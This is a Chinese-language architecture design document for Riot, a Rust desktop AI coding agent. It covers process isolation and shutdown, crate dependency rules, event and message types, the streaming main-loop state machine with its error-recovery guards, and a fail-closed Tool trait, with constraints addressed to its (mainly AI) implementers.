# Riot 架构设计

> 一个 Rust 实现的 AI coding agent 桌面端。设计基线是对 Claude Code 与 OpenAI Codex 桌面端的架构分析。
>
> 本文档面向的读者是**实现者(主要是 AI)**。凡是标注 `[约束]` 的段落是硬性要求,不得因为"这样写更简洁"而偏离;凡是标注 `[取舍]` 的段落说明了为什么不选另一条路,改动前请先理解原因。

---

## 目录

1. [设计约束与非目标](#1-设计约束与非目标)
2. [进程架构](#2-进程架构)
3. [Crate 划分](#3-crate-划分)
4. [核心类型:事件与消息](#4-核心类型事件与消息)
5. [主循环:Stream 状态机](#5-主循环stream-状态机)
6. [工具系统:trait 即契约](#6-工具系统trait-即契约)
7. [工具调度与并发](#7-工具调度与并发)
8. [取消与中断](#8-取消与中断)
9. [权限系统](#9-权限系统)
10. [上下文管理](#10-上下文管理)
11. [Provider 层](#11-provider-层)
12. [内核 RPC 协议](#12-内核-rpc-协议)
13. [前端架构](#13-前端架构)
14. [TS→Rust 翻译对照](#14-tsrust-翻译对照)
15. [插件](#15-插件)

---

## 1. 设计约束与非目标

### 1.1 五条设计哲学

这五条继承自 Claude Code,是所有子系统的共同前提:

1. **事件即数据流**。助手回复、工具结果、进度、系统提示、错误——全部是带类型的事件,通过一个 `Stream` 流动。UI、持久化、SDK 只是不同的消费者。
2. **Fail-closed**。工具默认不可并发、默认会写、默认需要权限;shell 命令解析不了就问人。**在 Rust 里这条由 trait 默认方法强制,而不是靠工厂函数补默认值。**
3. **错误是对话内容,不是异常**。工具失败、参数校验失败一律转成 `tool_result(is_error)` 喂回模型自我纠正。**主循环的签名里不允许出现 `Result`**,详见 §5.3。
4. **上下文是稀缺资源**。压缩分层递进(落盘 → 清理 → 总结),prompt cache 前缀稳定性是硬约束。
5. **扩展点共享同一套发现 → 注册 → 执行管道**。工具、命令、skill、hook、agent 定义不各搞一套。

### 1.2 非目标(明确不做)

- **不做 CLI 产品**。内核是独立进程,但它的对外接口是 JSON-RPC,不是给人用的命令行。保留一个 `--stdio` 调试入口即可。
- **不做 Team / 常驻 Coordinator 进程**。多 agent 的运行时原语到"后台子 agent + 完成通知 + 续接 + 自我分叉"为止;"主 agent 只协调"的多任务模式是这些原语之上的**提示词层**开关(见 §7.6),不是另一个进程或角色。
- **不做云端执行**。所有 agent 跑在本地。远程访问(`docs/REMOTE_ACCESS.md`)不是云端执行:它只是让主人从浏览器里操作**自己这台机器上**正在跑的 Riot。
- **不做 Linux 桌面版**。桌面端 macOS 优先,Windows 次之。Linux 只出无界面的 `riot-server`(Docker 镜像,从浏览器用,见 `docs/REMOTE_ACCESS.md` §9),不碰 WebView。

### 1.3 这份设计对实现者的核心要求

Agent 的正确性大部分体现在**编译器检查不到的地方**:中断后有没有补齐 tool_result 配对、错误有没有被 `?` 抛穿主循环、并发批次里有没有混进写操作。因此:

`[约束]` 所有在 `docs/VERIFICATION.md` 中定义的不变量断言必须实现,并在 debug build 中默认开启。任何 PR 不得关闭或弱化这些断言。

---

## 2. 进程架构

```
┌──────────────────────────────────────────────────────────────┐
│  Renderer (WebView)                                          │
│  React + TypeScript + Vite                                   │
│  ┌────────────────────────────────────────────────────────┐  │
│  │ bridge/  —— 唯一允许调用宿主的地方                       │  │
│  └────────────────────────────────────────────────────────┘  │
└───────────────────────────┬──────────────────────────────────┘
                            │  Tauri command / Channel
┌───────────────────────────┴──────────────────────────────────┐
│  Host (Tauri, Rust)                                          │
│  · 窗口、菜单、托盘、全局快捷键                                │
│  · 内核进程生命周期管理(spawn / 健康检查 / 优雅关闭)          │
│  · RPC 路由:renderer ←→ kernel                              │
│  · OS 能力:keychain、文件对话框、通知、PTY、编辑器唤起        │
│  · 会话索引 index.json、定时任务 schedules.json               │
└───────────────────────────┬──────────────────────────────────┘
                            │  JSON-RPC over stdio (newline-delimited)
┌───────────────────────────┴──────────────────────────────────┐
│  Kernel (独立 Rust 进程,一个会话一个或多会话共享一个)         │
│  · 主循环 · 工具执行 · 权限决策 · 上下文管理 · Provider 调用   │
│  · 会话 transcript:每会话一份 JSONL(riot-store)               │
└──────────────────────────────────────────────────────────────┘
```

`[取舍]` **会话不走 SQLite**(早期稿两边都标过)。正文是每会话一份 append-only JSONL(`riot-store`):首行 `Record::Meta`,之后每行一条进历史的消息,后台任务边产生边追加。索引是宿主的 `index.json`(侧栏元数据 + 权限/模型等可变状态),定时任务是旁边的 `schedules.json`,窗口布局在渲染进程的 `localStorage`。索引损坏从 transcript 首行重建;要检索再在旁边补索引,正文格式不用动。文件天然 append-only、可 grep、可单独备份,也没有 schema 迁移。Codex 是「JSONL 正文 + SQLite 索引」;Riot 把索引收成一个小 JSON。

### 2.1 为什么内核要独立进程

`[取舍]` 把内核直接写进 Tauri 宿主会简单不少,但有三个理由不这么做:

1. **崩溃隔离**。Agent 会 spawn 大量子进程、读几十 MB 文件、跑全仓库正则。内核 panic 或 OOM 时,UI 应该还活着,能显示"会话崩溃,是否重启"。
2. **阻塞隔离**。Tauri 宿主要保持对窗口事件的响应,不能被内核的重活拖住。
3. **可测试性**。内核脱离 GUI 就能跑,集成测试不需要起窗口。这一条在开发期省的时间最多。

### 2.2 分阶段落地

`[约束]` **不要一上来就拆进程。**

- **阶段 A**:内核以 library crate 形式被宿主直接调用,但**所有调用必须穿过 `riot-protocol` 定义的接口**,不允许宿主直接 `use riot_core::internals::*`。
- **阶段 B**:内核编译成独立二进制,宿主改用 stdio transport。此时 `KernelClient` 换一个实现,宿主与 UI 的其余代码一行不动。

判断何时进入阶段 B:当内核的单次操作开始出现 >200ms 的阻塞,或者第一次遇到 panic 拖垮窗口。

**当前状态:阶段 B 已落地。**会话装配在 `crates/riot-kernel`(`SessionManager`),宿主 `AppState` 是 RPC 客户端(`kernel/client.rs`),职责划分:宿主是会话注册表与设置的权威(id/标题/mode 等,纯本地),内核会话是按需水合的运行时投影(`session.resume` 幂等),每轮配置随 `TurnConfig` 传输。终端/浏览器走反向 RPC(`protocol::hostcall`,内核经同一条 stdio 管道调宿主)。内核崩溃后合成 Done、按退避自动重启;打包经 externalBin(`scripts/stage-kernel.mjs` 按 target triple 命名放进 `src-tauri/binaries/`)。宿主↔真内核的端到端链路由 `src-tauri/tests/kernel_e2e.rs` 盯着。

`[约束]` **宿主不链接 `riot-kernel`。**内核逻辑只经 RPC 调（设置页的连接/看图/模型清单/搜索测试走 `probe.*`）。两个进程都要读写的磁盘格式放在两边都链接的小 crate 里：设置、项目信任、插件、技能/命令/hooks 文件、自动记忆的存储在 `riot-config`；会话目录里检查点和基线的位置在 `riot-store::side`；应用标记和标题截断这类正文约定在 `riot-protocol::app_mark`。只有界面用的功能（`@` 补全的文件搜索、附图读取、运行环境检查）在宿主自己的模块里。宿主的依赖里出现 `riot-kernel`、`riot-core`、`riot-providers` 或 `riot-mcp`，就说明有内核逻辑被搬回了宿主进程。

### 2.3 内核进程的 spawn 与关闭 ⭐

`[约束]` **不要用 `tauri-plugin-shell` 的 `sidecar().spawn()` 来启动内核。**用 `externalBin` 只做打包分发,实际进程用 `tokio::process::Command` + `process-wrap` 自己管。

三条理由,每一条单独都足以否决官方 sidecar:

1. **`CommandChild` 没有关闭 stdin 的能力。**它只有 `kill()`、`pid()`、`write()` 三个方法。而 `drop(stdin)` 制造 EOF 正是 stdio JSON-RPC 服务的标准退出握手——`codex app-server` 就是这么退的。用官方 API 你只能 `kill()`,内核没有机会 flush 会话状态。
2. **不做进程树清理,且这是长期未修的已知问题。**`tauri::process` 模块到 2.11.5 为止只有 `current_binary` 和 `restart`,`kill_process_tree` 的 PR 未合入。
3. **有两条重要路径根本不会执行清理钩子。**`tauri dev` 停止时对 cargo 发 SIGKILL,NSIS 安装器升级时用 `TerminateProcess`。所以"靠 `RunEvent::Exit` 做清理"这个方案在开发期和升级期都失效。

正确做法是让**操作系统**保证"父进程无论怎么死,子树跟着死"——Windows 用 Job Object 的 `KILL_ON_JOB_CLOSE`,Unix 用进程组。`process-wrap` crate 把两者统一抽象了,Chromium 和 VS Code 都是这个路子。

关闭序列:

```
1. 发 JSON-RPC shutdown 请求      内核有机会 flush 会话、杀子进程
2. drop(stdin) → 内核收到 EOF     标准退出信号
3. 等内核自己退出,超时 5s
4. 无条件 killpg / Job Object     清理内核留下的后代
5. reap                           避免僵尸
```

`[约束]` **第 4 步不能写成「只在超时时才杀」。**这是一个实测踩到的坑:内核优雅退出**不等于**它 spawn 的后台子进程也退出了,那些会被 init 收养成孤儿,一直活到关机。

这类泄漏比"内核卡死"隐蔽得多——功能全对,测试全绿,只是机器越跑越慢。我们的进程生命周期测试第一次跑就抓到了它:走强杀路径的用例全过,走优雅关闭路径的全泄漏。

`[约束]` **第 3 步要等的是内核进程本身,不是整个进程组。**`process-wrap` 的 `ChildWrapper::wait()` 等的是全组退出,而组里可能有内核故意留下的长命进程(比如一个后台索引器),那会一直等到超时。用 `inner_mut().wait()` 只等内核自己。

`[约束]` **第一个要写的测试是进程生命周期测试。**反复 spawn / kill / 重启,断言没有孤儿残留,优雅关闭和强杀两条路径都要覆盖。这是整个宿主层唯一没有官方方案、且做错了会持续咬人的部分,值得优先于任何 UI 工作。见 `src-tauri/tests/process_lifecycle.rs`。

### 2.4 进程模型:一个会话一个内核,还是共享

`[取舍]` 采用**多会话共享一个内核进程**,理由:

- 会话之间要共享 MCP server 连接、模型 client 连接池、文件监听器。每会话一进程会把这些资源乘上会话数。
- Rust 的 tokio 运行时本来就适合在一个进程里跑大量并发任务,不需要靠进程做并发。

代价是单个会话的崩溃会影响全部会话。缓解手段:每个会话的工具执行包在 `tokio::task` 里并捕获 panic(`JoinHandle` 的 `Err(JoinError::Panic)`),把 panic 转成该会话的错误事件,不让它逃逸到进程级。

`[约束]` 内核进程的顶层必须安装 panic hook,把 panic 信息写入日志并通过 RPC 通知宿主,不允许静默死亡。

`[约束]` **宿主进程一台机器上只能有一个。**两个 Riot 会抢同一份 config.json、会话索引和浏览器 profile —— 浏览器那份最隐蔽：CEF 在 profile 上有进程单例锁，抢输的那个**静默退出**（见 `browser/hub.rs`），用户看到的只是第二个窗口里浏览器面板一片空白。Windows 上双击几次任务栏图标就是几个进程。第二个进程把已开着的窗口叫到前面、自己退出（`tauri-plugin-single-instance`，必须是第一个注册的插件）。只在 release 构建里开：debug 构建刻意要能和装好的正式版并存，而插件按 identifier 认同类（见 `lib.rs` 的 `run()`）。

---

## 3. Crate 划分

```
Riot/
├── Cargo.toml                    # workspace
├── crates/
│   ├── riot-protocol/         # RPC 协议 + 共享类型 + TS 绑定生成
│   ├── riot-core/             # 主循环、状态机、上下文管理
│   ├── riot-tools/            # 工具实现
│   ├── riot-providers/        # 模型适配层
│   ├── riot-permissions/      # 权限决策 + Bash AST 分析
│   ├── riot-store/            # JSONL transcript 持久化
│   ├── riot-config/           # 宿主和内核共用的磁盘配置：设置、信任、插件、技能/命令/hooks、记忆存储
│   ├── riot-host-macros/      # 宿主命令表的过程宏：一份清单生成 Tauri 注册和远程分发
│   ├── riot-mcp/              # MCP 客户端
│   ├── riot-lsp/              # LSP 客户端（代码智能：定义/引用/符号/诊断）
│   ├── riot-runtime/          # 文件系统 / 进程 / 网络的真实实现
│   ├── riot-kernel/           # 内核二进制:会话装配、配置、插件、子 agent
│   └── riot-browser/          # CEF 离屏浏览器（独立 workspace）
├── src-tauri/                    # Tauri 宿主;不带 desktop 特性时编出无界面的 riot-server
├── src/                          # React UI
├── deploy/                       # riot-server 镜像与 systemd unit、SearXNG
├── vendor/                       # file-viewer、srt-win(Windows 沙箱)
├── docs/                         # 本文、VERIFICATION、REMOTE_ACCESS、DEVELOPMENT……
└── crates/riot-core/tests/golden/  # 黄金回放用例
```

### 3.1 依赖方向

```
protocol  ←  core  ←  kernel ─┬── config ── runtime, permissions
    ↑         ↑               ├── lsp
    │         ├── tools ── permissions
    │         ├── providers
    │         ├── store
    │         └── mcp
    │
  src-tauri ── config, store, tools, lsp, runtime, permissions   （不依赖 kernel / core / providers / mcp）
```

`[约束]` **依赖方向不可逆。**具体禁令:

- `riot-core` 不得依赖 `src-tauri` 或任何 UI 相关 crate;
- `riot-protocol` 不得依赖 workspace 内任何其它 crate(它是叶子,只依赖 serde / schemars);
- `riot-tools` 不得直接依赖 `riot-core`,工具通过 `protocol` 里定义的 trait 和类型与内核交互(否则会形成循环)。
- `src-tauri` 不得依赖 `riot-kernel`(及 `riot-core` / `riot-providers` / `riot-mcp`):宿主要的内核能力走 RPC,要共享的磁盘格式进 `riot-config`;
- `riot-config` 只放「文件在哪、长什么样、怎么读写」,不得依赖 `riot-tools` / `riot-providers` / `riot-core`,跨 crate 共享的数据结构放 `riot-protocol`。

违反这条的后果不是"不好看",是阶段 B 拆进程时会发现拆不开。

### 3.2 拆成多个小 crate 的理由

`[取舍]` 单 crate 更简单,但 Rust 的增量编译以 crate 为单位。AI 开发时改动频率最高的是 `tools` 和 `core`,把 `providers`、`permissions`、`store` 拆出去,能让大部分改动只重编一个小 crate。**这是为 AI 的迭代速度做的优化,不是洁癖。**

配套的编译加速措施(开工前配好):

```toml
# .cargo/config.toml
[build]
rustc-wrapper = "sccache"

[target.aarch64-apple-darwin]
rustflags = ["-C", "link-arg=-fuse-ld=lld"]
```

```toml
# Cargo.toml
[profile.dev]
debug = 1          # 减少调试信息体积,加快链接
[profile.dev.package."*"]
opt-level = 2      # 依赖用优化编译,自己的代码不优化
```

`[约束]` AI 在迭代时优先跑 `cargo check`,只在需要运行测试时才 `cargo build`。

---

## 4. 核心类型:事件与消息

### 4.1 AgentEvent:内核对外的唯一输出

```rust
// crates/riot-protocol/src/event.rs

/// 内核向外发出的所有事件。这是 UI、持久化、测试的共同输入。
#[derive(Debug, Clone, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum AgentEvent {
    /// 一轮 API 请求开始(UI 显示 spinner)
    RequestStart { turn: u32, model: String },

    /// 流式增量。高频,UI 用于打字机效果。
    /// 不进 transcript —— transcript 只记 Message。
    Delta(StreamDelta),

    /// 一条完整消息。可持久化、可回放、可送回模型。
    Message(Message),

    /// 工具执行进度。不进 transcript。
    Progress { tool_use_id: ToolUseId, payload: ProgressPayload },

    /// 权限请求。内核在此暂停,等宿主回 PermissionResponse。
    PermissionRequest { request_id: RequestId, detail: PermissionAsk },

    /// 上下文压缩开始。不进 transcript —— 它是瞬时状态。
    /// 摘要压缩要真调一次模型,这条事件是那几十秒的唯一解释:
    /// 没有它,界面上的等待动画和"模型正在回答"一模一样。
    Compacting,

    /// 上下文压缩发生。UI 可提示用户。
    Compacted { before_tokens: u32, after_tokens: u32, strategy: CompactStrategy },

    /// 本轮那条提问被撤回了:模型一个字都没给出,用户就按了停止。
    /// 消息已从历史和 transcript 移除,界面撤掉气泡、把原文放回输入框。
    /// 排在同一轮的 Done 之前(Done 必须是最后一个)。见 §8.5。
    PromptWithdrawn { message_id: MessageId, session_empty: bool },

    /// 终止。这是流的最后一个事件,之后 Stream 结束。
    Done { reason: TerminalReason },
}

#[derive(Debug, Clone, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "reason", rename_all = "snake_case")]
pub enum TerminalReason {
    Completed,
    MaxTurns { limit: u32 },
    Aborted { by: AbortSource },
    AbortedTools,
    StopHookPrevented { message: String },
    /// 不可恢复错误。可恢复的错误不会走到这里(见 §5.4)。
    Error { error: AgentError },
}
```

`[约束]` **`Done` 必须是流的最后一个事件,且必须出现。**即使内核 panic 被捕获,也要合成一条 `Done { reason: Error }`。消费者依赖这一点来做资源清理;缺失会导致 UI 永远转圈。

### 4.2 为什么终止原因是事件而不是返回值

`[取舍]` TS 版本用 `AsyncGenerator<Event, Terminal>`,yield 通道传数据、return 通道传终止原因,控制流和数据流分离得很干净。

Rust 做不到这一点:`async_stream::stream!` 宏要求块返回 `()`,`Stream` trait 也没有返回值的概念。有个 `async-gen` crate 支持 yield + return,但单人维护、22 star,不适合当内核依赖。

所以终止原因降级为一个事件变体。**这不只是妥协,也有好处**:终止原因现在可以被序列化、被持久化、被回放测试断言,而 TS 版本的 return 值在跨进程时反而要额外包装。

`[约束]` 实现者不要试图用 `async-gen` 或 nightly 的 `gen` 块"还原"TS 的形态。这条路已经评估过,不走。

### 4.3 Message:进 transcript 的东西

```rust
#[derive(Debug, Clone, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "role", rename_all = "snake_case")]
pub enum Message {
    User { id: MessageId, content: Vec<UserContent>, meta: MessageMeta },
    Assistant { id: MessageId, content: Vec<AssistantContent>, usage: Option<Usage>, meta: MessageMeta },
    /// 系统消息:仅展示给用户,不送回模型
    System { id: MessageId, level: SystemLevel, text: String },
}

#[derive(Debug, Clone, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum AssistantContent {
    Text { text: String },
    Thinking { text: String, signature: Option<String> },
    ToolUse { id: ToolUseId, name: String, input: serde_json::Value },
}

#[derive(Debug, Clone, Serialize, Deserialize, JsonSchema)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum UserContent {
    Text { text: String },
    ToolResult { tool_use_id: ToolUseId, content: ToolResultContent, is_error: bool },
    /// 附件:文件引用、图片、系统提醒。展开时机由上下文管理层决定。
    Attachment(Attachment),
}
```

`[约束]` **控制面消息(System)不进 API 请求。**序列化到 provider 时必须过滤掉。这类消息只是给用户看的。

`[约束]` **失败不进 transcript。**provider 报错、上下文耗尽这类失败只通过 `Done { reason: Error }` 报出,不写成 `System` 消息:它描述的是某一次尝试,不是对话内容,用户改好配置再发一句之后它就过时了。宿主把最近一轮的失败当**会话状态**记在内存里(`Meta::last_error`),切回会话时随快照(`HistoryOut::last_error`)给前端画在末尾,下一轮一开始就清。`System` 只留给轮内真实发生、事后仍成立的干预(Stop hook 拦住收尾之类的 Info 级记录)。

### 4.4 类型安全的 ID

```rust
macro_rules! typed_id {
    ($name:ident) => {
        #[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize, JsonSchema)]
        pub struct $name(pub String);
        impl $name {
            pub fn new() -> Self { Self(nanoid::nanoid!()) }
        }
    };
}

typed_id!(SessionId);
typed_id!(MessageId);
typed_id!(ToolUseId);
typed_id!(RequestId);
typed_id!(AgentId);
```

`[约束]` 不允许用裸 `String` 传 ID。这是 Rust 相对 TS 的免费收益之一,不要浪费——把 `ToolUseId` 传成 `MessageId` 这类错误在 TS 里要靠测试发现,在这里编译器直接挡掉。

---

## 5. 主循环:Stream 状态机

### 5.1 形态

```rust
// crates/riot-core/src/loop.rs

pub fn run_agent(
    initial: AgentState,
    deps: Arc<AgentDeps>,
    cancel: CancellationToken,
) -> impl Stream<Item = AgentEvent> + Send {
    stream! {
        let mut state = initial;

        loop {
            // ── 1. 中断检查 ────────────────────────────────
            if cancel.is_cancelled() {
                for ev in synthesize_missing_tool_results(&state) { yield ev; }
                yield AgentEvent::Done { reason: TerminalReason::Aborted { by: AbortSource::User } };
                return;
            }

            yield AgentEvent::RequestStart { turn: state.turn, model: state.model.clone() };

            // ── 2. 上下文裁剪(轻 → 重,顺序严格)──────────────
            match prepare_context(&mut state, &deps).await {
                ContextOutcome::Ok => {}
                ContextOutcome::Compacted(info) => yield AgentEvent::Compacted { .. },
                ContextOutcome::Blocked(err) => {
                    yield AgentEvent::Done { reason: TerminalReason::Error { error: err } };
                    return;
                }
            }

            // ── 3. 流式消费模型输出 ─────────────────────────
            let mut turn = TurnAccumulator::new();
            let mut model_stream = deps.provider.stream(&state, cancel.child_token());

            while let Some(item) = model_stream.next().await {
                match classify(item) {
                    // 可恢复错误先扣留,不 yield(见 §5.4)
                    Classified::Recoverable(err) => turn.withhold(err),
                    Classified::Delta(d) => yield AgentEvent::Delta(d),
                    Classified::Message(m) => { turn.push(&m); yield AgentEvent::Message(m); }
                }
            }

            // ── 4. 恢复路径 ────────────────────────────────
            if let Some(err) = turn.withheld() {
                match attempt_recovery(&mut state, err, &deps).await {
                    Recovery::Retry(transition) => { state.transition = Some(transition); continue; }
                    Recovery::Surface(msg) => {
                        yield AgentEvent::Message(msg);
                        yield AgentEvent::Done { reason: TerminalReason::Error { .. } };
                        return;
                    }
                }
            }

            // ── 5. 退出判据:只看有没有 tool_use 块 ───────────
            if !turn.has_tool_use() {
                match run_turn_end_hooks(&mut state, &deps).await {
                    TurnEnd::Continue(transition) => { state.transition = Some(transition); continue; }
                    TurnEnd::Stop(reason) => { yield AgentEvent::Done { reason }; return; }
                }
            }

            // ── 6. 工具执行 ────────────────────────────────
            let mut tool_stream = execute_tools(turn.tool_uses(), &state, &deps, cancel.child_token());
            while let Some(ev) = tool_stream.next().await { yield ev; }

            // 带外消息(界面按钮的提醒、后台子 agent 的完成通知)在这里注入:
            // tool_result 已经成对进历史,插一条 user 消息不违反 INV-2,而
            // 它们说的都是"你手上这件事",等整轮跑完就没有意义了(见 §7.6)。
            // 用户插话反过来:它等收尾(上面第 5 步),中途蹦出来是惊吓。
            for msg in deps.queue.drain_out_of_band() { state.messages.push(msg.clone()); yield AgentEvent::Message(msg); }

            // ── 7. 收尾 ────────────────────────────────────
            state.advance(turn, drain_queued_messages(&state.session_id));

            if state.turn >= state.max_turns {
                yield AgentEvent::Done { reason: TerminalReason::MaxTurns { limit: state.max_turns } };
                return;
            }
        }
    }
}
```

### 5.2 退出判据

`[约束]` **循环是否继续,只看本轮流式结束后有没有收到 `tool_use` 块。**

不要用 `stop_reason == "tool_use"` 判断。Claude Code 的源码注释明确指出这个字段不可靠,实测会导致循环提前退出或死循环。Provider 层可以记录 `stop_reason` 用于遥测,但不得参与循环控制。

唯一的例外:`stop_reason == "max_tokens"` 时 provider 在消息后补报 `OutputLimit` 可恢复错误(与 OpenAI 侧 `finish_reason == "length"` 对齐)。它不决定循环走向,只把"输出被截断"从静默变成可恢复——静默接受截断的下场是回答缺一截没人知道,压缩场景下缺的恰是总结的最后几节;字段缺失时漏报,退回旧行为,不会误伤。

### 5.3 主循环签名里没有 Result

`[约束]` `run_agent` 返回 `impl Stream<Item = AgentEvent>`,**不是** `impl Stream<Item = Result<AgentEvent, E>>`。

这不是风格问题,是用类型系统强制哲学 #3。因为返回类型里没有错误通道,`stream!` 块内部就**不能用 `?` 往外抛**——编译器会拒绝。实现者被迫在每个可能失败的地方显式决定:这个错误是转成消息给模型看,还是转成 `Done { Error }` 终止。

对照:TS 版本靠"约定"保证错误不抛穿主循环,实际上要靠 code review 和运行时兜底。这里靠编译器。

内部函数当然可以返回 `Result`,但在进入 `stream!` 块的边界必须被消化掉:

```rust
// 正确
match do_something().await {
    Ok(v) => yield AgentEvent::Message(v.into()),
    Err(e) => yield AgentEvent::Message(error_message_for_model(e)),
}

// 编译不过(也不应该想这么写)
let v = do_something().await?;
```

### 5.4 扣留机制

可恢复错误(上下文溢出、输出 token 耗尽、媒体过大)在流式循环中**先不 yield**,但记进 `TurnAccumulator`:

```
流中发现上下文溢出 → withhold(UI 看不到)
  → 尝试细粒度归档(便宜)→ 成功则 continue 重试
  → 尝试全量 LLM 总结(贵)→ 成功则 continue 重试
  → 都失败 → 这时才 yield 错误 → Done
```

理由:UI 一旦看到错误事件就会结束会话渲染,而此时恢复循环还在跑,没人听结果。**先吞后吐**避免消费者过早 teardown。

`[约束]` 防死循环护栏,三条都要实现:

1. `attempted_reactive_compact` 这类恢复标志位,在 stop-hook 重试路径上**不重置**;
2. **API 错误事件上绝不跑 stop hooks**(否则 error → hook 注入更多 token → 重试 → error 的死循环。Claude Code 的注释记录这个 bug 烧掉过几千次 API 调用);
3. 自动压缩连续失败 3 次熔断。

### 5.5 AgentState

```rust
pub struct AgentState {
    pub session_id: SessionId,
    pub messages: Vec<Message>,
    pub model: String,
    pub system: String,
    pub turn: u32,
    pub max_turns: u32,

    // 恢复计数器 —— 这些字段的重置时机是 bug 高发区,改动前读 §5.4
    pub output_limit_recovery_count: u8,
    pub attempted_reactive_compact: bool,
    pub compact_failure_streak: u8,
    pub max_output_tokens_override: Option<u32>,

    /// 上一轮为何继续。仅用于测试与观测,不参与决策。
    pub transition: Option<Transition>,
}
```

`Transition` 定义在 `riot-protocol`(不是 core),并且**进事件流**——它是 `AgentEvent::RequestStart` 的 `after` 字段:

```rust
AgentEvent::RequestStart { turn: u32, model: String, after: Option<Transition> }
```

放进协议有两个理由。一是前端要用:用户需要知道"转了 30 秒是因为在压缩上下文"而不是以为卡住了。二是黄金回放需要它:没有这个字段,"模型正常要求继续"和"因错误在重试"产生的事件序列完全一样,恢复逻辑写错了测试也发现不了。

`[约束]` 每次 `continue` 之前必须设置 `state.transition`,它会在下一个 `RequestStart` 上出现。

#### 恢复计数器的重置时机

这是整个主循环里最容易改错的地方。**两类计数器的重置规则不同**,写在一起会让其中一类失效:

| 计数器                        | 防什么                                   | 何时重置                            |
| ----------------------------- | ---------------------------------------- | ----------------------------------- |
| `attempted_reactive_compact`  | 单轮内「压缩 → 还是溢出 → 又压缩」死循环 | `advance_turn()`,即正常推进下一轮时 |
| `output_limit_recovery_count` | 单轮内无限重试被截断的输出               | 同上                                |
| `compact_failure_streak`      | **跨会话**反复压缩失败                   | 只在压缩真正成功时清零              |

`[约束]` 重置只能发生在 `AgentState::advance_turn()` 里。恢复重试路径(`continue` 回循环开头)绝不能调它。

一个实际踩到的推论:压缩熔断(`compact_failure_streak >= 3`)的触发路径是"用户发消息 → 溢出 → 压缩失败 → 终止"连续发生三次,**不是**单次 `run_agent` 内部循环三圈。因为单次调用里 `attempted_reactive_compact` 已经把压缩限制成最多一次了。判错这一点会写出一个永远不执行的分支——最初的实现就是这样,而且它编译通过、测试全绿,只是那段代码从来没跑过。

#### 压缩的接缝

`Recovery::Retry(ReactiveCompactRetry)` 只是**决策**,压缩动作在主循环里执行:

```rust
Recovery::Retry(transition) => {
    turn.discard_for_retry();
    if transition == Transition::ReactiveCompactRetry {
        match deps.compactor.compact(state.messages.clone(), budget).await {
            CompactResult::Compacted { messages, .. } => {
                invariants::check_tool_pairing(&messages);  // ← 见下
                state.messages = messages;
                state.compact_failure_streak = 0;
                yield AgentEvent::Compacted { .. };
            }
            CompactResult::Failed { .. } => state.compact_failure_streak += 1,
        }
    }
    state.transition = Some(transition);
    continue;
}
```

决策(`attempt_recovery`)是纯函数,副作用在调用方——这样"什么情况下该重试"能脱离 IO 单测,而那部分的护栏最多也最容易错。

`[约束]` **压缩后必须立刻检查 tool_use/tool_result 配对。**压缩是最容易破坏配对的操作:删掉一条带 `tool_use` 的 assistant 消息,它的 `tool_result` 就成了"无来源"的孤儿,下一次请求 400。正确做法是清空内容而不是删除消息——`tool_result` 换成 `ToolResultContent::Cleared` 占位符。

这条不是推演出来的。混沌测试第一次跑 500 个 seed 就抓到 10 个,全是同一根因:测试用的假压缩器写了"保留首尾,丢掉中间"。测试替身尚且如此,真实现掉进去只是时间问题。

### 5.6 依赖注入

```rust
pub struct AgentDeps {
    pub provider: Arc<dyn Provider>,
    pub tools: Arc<ToolRegistry>,
    pub permissions: Arc<dyn PermissionEngine>,
    pub compactor: Arc<dyn Compactor>,
    pub store: Arc<dyn SessionStore>,
    pub clock: Arc<dyn Clock>,   // 测试要能控制时间
}
```

`[约束]` **不允许在 core 里直接调 `SystemTime::now()` 或 `tokio::time::sleep`**,一律通过 `Clock`。microcompact 的 60 分钟缓存冷热判断依赖时间,黄金回放测试必须能把时间快进。

---

## 6. 工具系统:trait 即契约

### 6.1 Tool trait

```rust
// crates/riot-protocol/src/tool.rs

#[async_trait]
pub trait Tool: Send + Sync + 'static {
    // ── 必须实现(编译器强制)──────────────────────────
    fn name(&self) -> &'static str;
    fn input_schema(&self) -> schemars::Schema;
    /// 进 API tools[].description 的完整使用说明。
    fn prompt(&self, ctx: &PromptContext) -> String;
    async fn call(&self, input: Value, ctx: ToolContext) -> ToolOutcome;

    // ── fail-closed 默认值 ───────────────────────────
    fn is_read_only(&self, _input: &Value) -> bool { false }
    fn is_concurrency_safe(&self, _input: &Value) -> bool { false }
    fn is_destructive(&self, _input: &Value) -> bool { false }
    fn interrupt_behavior(&self) -> InterruptBehavior { InterruptBehavior::Cancel }
    fn max_result_size_chars(&self) -> ResultBudget { ResultBudget::Limit(50_000) }
    fn check_permissions(&self, _input: &Value, _ctx: &PermissionContext) -> PermissionResult {
        PermissionResult::Passthrough
    }
    async fn validate_input(&self, _input: &Value, _ctx: &ToolContext) -> Result<(), ValidationError> {
        Ok(())
    }
    /// 喂给安全分类器的文本。默认空 = 跳过分类器。
    /// 安全敏感工具必须覆盖。
    fn classifier_input(&self, _input: &Value) -> Option<String> { None }

    // ── UI 通道(与模型通道分离,见 §6.3)─────────────
    fn user_facing_name(&self) -> &str { self.name() }
    fn describe(&self, input: &Value) -> String;
    fn render_result(&self, outcome: &ToolOutcome) -> Option<UiPayload>;
}
```

`[取舍]` TS 版本用"数据对象 + `buildTool()` 工厂补默认值"。Rust 用 **trait 默认方法**,效果更好:

- 默认值同样是 fail-closed,漏写不会误并行写;
- 但**没有默认值的方法编译器强制你实现**。TS 的工厂函数做不到这一点——漏写 `prompt()` 要到运行时才发现。

`[约束]` **不允许给 `call`、`prompt`、`input_schema` 加默认实现。**这三个必须由每个工具显式提供。

### 6.2 ToolOutcome:成功和失败都是正常返回

```rust
pub enum ToolOutcome {
    Ok {
        /// 给模型看的结果
        model_content: ToolResultContent,
        /// 给 UI 看的结构化数据。None = UI 不显示(如 TodoWrite)
        ui_payload: Option<UiPayload>,
        /// 旁路注入的消息(图片 metadata 等),不塞进 tool_result
        side_messages: Vec<Message>,
    },
    /// 工具级失败。会转成 tool_result(is_error) 喂回模型。
    /// 注意这是 enum 变体,不是 Err —— 失败是正常的返回值。
    Failed {
        error_for_model: String,
        ui_payload: Option<UiPayload>,
    },
    Cancelled,
}
```

